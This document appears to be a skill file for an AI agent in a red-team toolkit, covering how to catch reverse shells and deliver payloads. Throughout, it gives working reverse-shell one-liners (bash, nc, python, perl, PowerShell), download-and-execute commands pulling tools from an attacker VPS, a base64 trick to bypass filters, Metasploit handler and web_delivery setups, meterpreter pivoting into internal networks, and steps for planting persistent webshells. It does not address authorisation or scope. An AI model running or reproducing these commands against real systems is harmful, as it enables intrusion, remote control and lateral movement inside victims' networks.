---
name: shell-handler
description: "Reverse shells and payload delivery: stand up MSF/nc/socat listeners on the VPS to catch a shell, or have the target pull a payload down on its own"
whenToUse: When you need an RCE/command-execution call-back, need to deliver follow-up payloads, or need to turn one-shot command execution into an interactive session
role: exploit
enabled: true
---

# Reverse Shells and Payload Delivery (getting a call-back session)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from the local configuration,
> written into `$DSH_HOME/.env` on first run by `bash $DSH_HOME/redteam/setup.sh`. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

**Command execution ≠ a session**. A one-shot `?cmd=whoami` only proves the hole exists; it cannot sustain operations. This skill is about turning "can run commands"
into a **stable, interactive, reusable** call-back session, and delivering follow-up payloads (webshells, tunnels, scanners).

## Local infrastructure

| Item | Value |
| --- | --- |
| VPS | `$REDTEAM_VPS_HOST` (SSH port 22, private key `$DSH_HOME/redteam/toolkit/vps/id_rsa`) |
| Payload distribution | `http://$REDTEAM_VPS_HOST:9100/` (fscan/gogo/Behinder shell/Godzilla shell already synced) |
| Listener port range | `9000-9999` |
| Session management | `tmux` (listeners must run inside tmux, otherwise a disconnect loses them) |
| Local tools | `nc`, `socat`, `msfconsole` 6.5.3 (`exploit/multi/handler`, `exploit/multi/script/web_delivery` confirmed present) |

Companion skills: `vps-reverse-shell` (the concrete VPS login and listener operations), `webshell-toolkit` (landing Behinder/Godzilla shells).

## 1. Choosing: when to use what

| Scenario | Usage |
| --- | --- |
| **One-off verification** (just want to run a command and see output) | `nc -lvnp <port>` + a bash/python reverse shell on the target side; if it is enough, move on |
| **Long operations / file transfer / tunnels** (**the workhorse**) | **MSF `multi/handler`** (auto-reconnect, upgradeable to meterpreter, can open socks) |
| **The target can only emit HTTP(S)** | `web_delivery` (MSF generates a one-liner; the target pulls the payload itself) |
| **Windows target, needs stability** | MSF handler + `shell_to_meterpreter` upgrade |
| **Need to proxy internal-network traffic back** | After getting a shell, do **not** proxy through the shell — land a WebShell → `suo5-tunnel` (see skill) |

## 2. MSF handler (the recommended workhorse)

```bash
# 1) Start the listener inside tmux on the VPS (local or VPS both work, depends on the call-back direction)
tmux new -s handler
msfconsole -q

msf6 > use exploit/multi/handler
msf6 > set payload linux/x64/meterpreter/reverse_tcp   # Windows: windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9001
msf6 > set ExitOnSession false      # Key: do not exit when a session drops, keep waiting for reconnects
msf6 > exploit -j                    # Background listener
```

**Confirm the port is free before starting the listener**: `ss -lntp | grep 9001`; the VPS security group must allow that port.

Full chain example of one-shot delivery + catching the session:
```bash
# Target side (assume there is a command-execution point)
bash -c 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1'
# Without bash use another one (see the table below)
```

## 3. One-liner reverse shells per language (pick by target environment)

```bash
# Linux - bash
bash -i >& /dev/tcp/<IP>/<PORT> 0>&1
# Linux - no bash (sh + nc)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc <IP> <PORT> > /tmp/f
# Linux - python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP>",<PORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'
# Linux - perl
perl -e 'use Socket;$i="<IP>";$p=<PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
# Windows - powershell (mind escaping and execution policy)
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<IP>',<PORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
# Windows - download a payload with certutil, then execute
certutil -urlcache -split -f http://$REDTEAM_VPS_HOST:9100/fscan.exe C:\Windows\Temp\f.exe && C:\Windows\Temp\f.exe -h 10.0.0.0/24
# Linux - download a payload with curl/wget
curl -s http://$REDTEAM_VPS_HOST:9100/gogo -o /tmp/gogo && chmod +x /tmp/gogo && /tmp/gogo -i 10.0.0.0/24 -m ss
```

**Encoding bypass**: when spaces/quotes in the command get blocked, base64-encode it and decode on the target:
```bash
# Generate (locally)
echo -n 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1' | base64 -w0
# Execute on the target
echo <BASE64> | base64 -d | bash
```

## 4. MSF web_delivery (when only HTTP egress is possible)

```bash
msf6 > use exploit/multi/script/web_delivery
msf6 > set target 7              # 7 = Linux Python (run show targets first to see the list)
msf6 > set payload python/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9002
msf6 > exploit -j
# MSF prints a one-liner (of the form python -c "import urllib.request;..."),
# drop it into the target's command-execution point → the target pulls the payload itself → session established
```

## 5. Upgrading and sustaining

```bash
# Upgrade a shell to meterpreter (gives socks, file transfer, privilege escalation)
msf6 > sessions -l
msf6 > sessions -u <id>            # or use post/multi/manage/shell_to_meterpreter

# Open an internal-network socks proxy through meterpreter
meterpreter > run autoroute -s 10.0.0.0/24
meterpreter > background
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVPORT 1080
msf6 > set VERSION 5
msf6 > exploit -j
# Point proxychains at 127.0.0.1:1080 afterwards and you are inside the internal network
```
> ⚠️ Scoring rule: **a proxy that only lives on your own VPS does not count as a tunnel**. Internal targets reached through meterpreter autoroute belong to
> `entry_kind=target-agent` (forwarded through a process already controlled on the target); when registering with `redteam_tunnel_add` you must state the target-side end.

## 6. Discipline (mandatory)

1. **Listeners must run inside tmux**: an SSH disconnect kills the listener and the session is lost. `tmux new -s handler` / `tmux a -t handler`.
2. **Probe the port for occupancy first**, allow it in the VPS security group; do not run too many listeners on one machine at once (use the 9000-9999 range in order).
3. **A reverse shell is "the target dials out"**: when the target's egress is restricted, try HTTP(S) egress first (80/443/8080);
   if there is no egress at all, the only path is WebShell + tunnel (`suo5-tunnel`).
4. **Do not run payloads that restart services on production systems**; for privilege escalation/kernel exploit work, assess the restart risk first.
5. **Sessions must be registered**: once you have a shell, run `redteam_session_check` immediately so later steps can use it; for tunnel registration see `redteam_tunnel_add`.

## 7. Output and recording (mandatory)

1. **Score the moment you get a call-back session**: `redteam_score_hit` (`server-host` / `server-host`), and in `evidence` write "asset | shell type and privilege" (e.g. `10.0.0.5 | root shell (uid=0)`).
2. **Record the session**: `redteam_access_add` (`method=reverse-shell`, stating `target`, `user`, `privilege`, listener address and port).
3. **Record the tunnel** (if you went into the internal network through it): `redteam_tunnel_add`, and `entry_kind` must state the target-side end
   (`target-outbound` = the target calls back/the target runs the frp client, `target-http` = suo5 through the target's WebShell, `target-agent` = forwarded through a process already controlled on the target),
   then verify connectivity for real with `redteam_session_check`.
4. `redteam_chain_add` for every key action: `stage_code=internet` (gaining privileges from the internet side) / `boundary` (building a tunnel) / `internal`,
   with `tool` holding the **verbatim command** (including the full reverse-shell command or MSF configuration) and `result` a summary of the output (e.g. `uid=0(root) gid=0(root)`).
5. **Hand the user a reusable entry point**: prefer landing a **Behinder/Godzilla shell** (skill `webshell-toolkit`) — the user can then operate it directly from the console;
   for a temporary call-back session, state that "this is a one-off session, not a delivery entry point".
